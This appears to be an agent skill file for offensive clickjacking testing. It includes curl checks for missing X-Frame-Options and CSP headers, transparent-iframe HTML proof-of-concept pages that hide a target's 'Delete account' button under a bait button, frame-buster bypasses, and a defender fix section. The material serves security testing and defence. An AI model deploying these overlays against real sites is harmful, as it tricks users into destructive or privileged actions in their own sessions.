---
name: offensive-clickjacking
description: Clickjacking and UI-redress testing — framing a target page in a transparent overlay so a victim's clicks/keystrokes land on sensitive controls they can't see. Covers confirming framability (absent X-Frame-Options and CSP frame-ancestors), building a transparent-iframe PoC, drag-and-drop and keystroke variants, double-framing to defeat weak frame-busters, and chaining framed state-changing actions (one-click account changes, OAuth consent, fund transfers) into account takeover or privilege actions. Use this when a sensitive, state-changing page lacks framing protection, or to demonstrate real impact from a "missing X-Frame-Options" finding. Trigger terms: clickjacking, UI redress, frame-ancestors, X-Frame-Options, transparent iframe, frame busting.
---

# Offensive Clickjacking

Clickjacking (UI redress) loads a target page inside an invisible frame on an attacker page, overlaid so the victim thinks they are clicking the attacker's content while their clicks actually hit the framed app's controls — in their authenticated session. The whole class exists because a page failed to forbid framing (`X-Frame-Options` / CSP `frame-ancestors`). Impact tracks the framed action: a one-click "delete account," "change email," "authorize app," or "confirm transfer" becomes a single tricked click. Severity is only real when the framed action is **state-changing and single-interaction**, so target those, not read-only pages.

## Quick Workflow

1. **Check framability.** Does the response set `X-Frame-Options` or CSP `frame-ancestors`? If neither, it is framable.
2. **Find a worthwhile action** — a sensitive control that completes in one or few clicks (email/password change, OAuth consent, role grant, transfer confirm).
3. **Build a transparent-overlay PoC** aligning the decoy under the real control.
4. **Handle defenses** — defeat weak JS frame-busters, account for SameSite on the framed requests.
5. **Confirm the action fires** from within the frame in an authenticated session.
6. **Record the missing header + the framed action**; `frame-ancestors 'none'` is the fix.

## Confirming Framability

```bash
curl -sI https://target.example/account/settings | grep -iE 'x-frame-options|content-security-policy'
```

- No `X-Frame-Options` and no CSP `frame-ancestors` → framable.
- `X-Frame-Options: SAMEORIGIN`/`DENY` or CSP `frame-ancestors 'self'|'none'` → protected (note: `X-Frame-Options: ALLOW-FROM` is deprecated/unsupported in modern browsers, so a site relying on it is often effectively unprotected).

## Proof of Concept

A minimal transparent-overlay PoC positions the real control under a decoy:

```html
<!DOCTYPE html>
<style>
  iframe { position:absolute; top:0; left:0; width:1024px; height:768px;
           opacity:0.0; z-index:2; }     /* set opacity:0.5 while aligning */
  #decoy { position:absolute; z-index:1; top:420px; left:360px; }
</style>
<div id="decoy"><button>Claim your free prize</button></div>
<iframe src="https://target.example/account/settings"></iframe>
<!-- Align the decoy under the target's real "Save"/"Confirm" button, then set opacity:0 -->
```

Develop with `opacity:0.5` to line up the decoy over the sensitive button, then drop to `0`. Variants:

- **Keystroke / drag-and-drop:** lure the victim to drag text/credentials into a framed field, or type into a framed input focused under the decoy.
- **Double-framing:** nest the target in two iframes to defeat naive `top != self` frame-busters that only check one level.
- **Multi-step:** chain several aligned clicks for flows needing confirm screens.

## Defeating Weak Defenses

- JS frame-busters (`if (top != self) top.location = self.location`) are bypassable with the `sandbox="allow-forms allow-scripts"` attribute (which can suppress navigation) or double-framing.
- Check whether the framed state-changing request relies on a cookie with `SameSite=Lax/Strict` — top-level framed POSTs may still send Lax cookies on navigation but not on background requests, so confirm the action actually completes.

## Framework-Specific Sources

Framing protection is a header the stack either sets or omits:

- **Django:** `X_FRAME_OPTIONS` (default `DENY` via `XFrameOptionsMiddleware`) — gaps appear when the middleware is removed or a view uses `@xframe_options_exempt`.
- **Rails:** `X-Frame-Options: SAMEORIGIN` is a default header; removed when `default_headers` is overridden.
- **Spring Security:** `frameOptions()` (default DENY) disabled via `.headers(h -> h.frameOptions(FrameOptionsConfig::disable))`, often for an embed feature.
- **Express:** `helmet.frameguard` / `contentSecurityPolicy({directives:{frameAncestors:...}})`; absent when helmet isn't used.
- **Nginx/Apache:** `add_header X-Frame-Options ...` / `Header always set Content-Security-Policy "frame-ancestors ..."`.

Note `X-Frame-Options: ALLOW-FROM` is deprecated and ignored by modern browsers, so a page relying on it is effectively unprotected — test, don't assume.

## Worked Example

Target: `/account/settings`, which has a one-click "Delete account" button.

Check framing protection:

```bash
curl -sI https://target.example/account/settings | grep -iE 'x-frame-options|content-security-policy'
# (no output — neither header present)
```

Neither `X-Frame-Options` nor CSP `frame-ancestors` is set, so the page is framable. Build a transparent-overlay PoC that places the real "Delete account" button under a decoy:

```html
<!DOCTYPE html>
<style>
  iframe { position:absolute; top:0; left:0; width:1100px; height:800px;
           opacity:0; z-index:2; }      /* opacity:0.5 while aligning */
  #bait  { position:absolute; z-index:1; top:560px; left:470px;
           padding:14px 22px; font:16px sans-serif; }
</style>
<div id="bait">🎁 Click to claim your reward</div>
<iframe src="https://target.example/account/settings"></iframe>
```

Develop at `opacity:0.5` to line the decoy up over the real Delete button, then set `opacity:0`. A victim who is logged in and clicks "claim your reward" actually clicks Delete in their own session. Confirm the action fires from within the frame (watch the request in devtools), accounting for `SameSite` on the state-changing request. Evidence = the missing headers plus the aligned PoC and the triggered request. For flows with a confirm dialog, chain multiple aligned clicks.

## Detection / Defender View

Pure header inspection — low false positive, naturally passive.

**Response-side markers (review-tier, effects only):**
- HTML responses (especially authenticated, state-changing pages) lacking **both** `X-Frame-Options` and CSP `frame-ancestors`.
- `X-Frame-Options: ALLOW-FROM ...` (deprecated → effectively unprotected in current browsers).
- CSP present but without a `frame-ancestors` directive (other CSP directives don't stop framing).

A detector flags the missing control; whether a *worthwhile* action sits on the page is the human's call (severity depends on the framed action, so this stays review-tier, never auto-confirmed).

**Defender fix:** send `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`) on every sensitive page, keep `X-Frame-Options: DENY|SAMEORIGIN` for legacy browsers, and require re-authentication or an un-framable confirmation step for critical actions.

## Engagement Cheatsheet

| Step | Action | Tell |
|---|---|---|
| Framability | check XFO + frame-ancestors | both absent |
| Target | find 1-click state change | email/role/transfer |
| Align | iframe opacity:0.5 | decoy over button |
| Weaponize | opacity:0 overlay | invisible frame |
| Bust-buster | double-frame / sandbox | frame-buster defeated |
| Confirm | action fires in-frame | state changed |

## Key References

- OWASP WSTG — Testing for Clickjacking; OWASP Clickjacking Defense Cheat Sheet.
- Robert Hansen & Jeremiah Grossman — original clickjacking research.
- MDN — `X-Frame-Options`, CSP `frame-ancestors`.
- CWE-1021: Improper Restriction of Rendered UI Layers or Frames.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
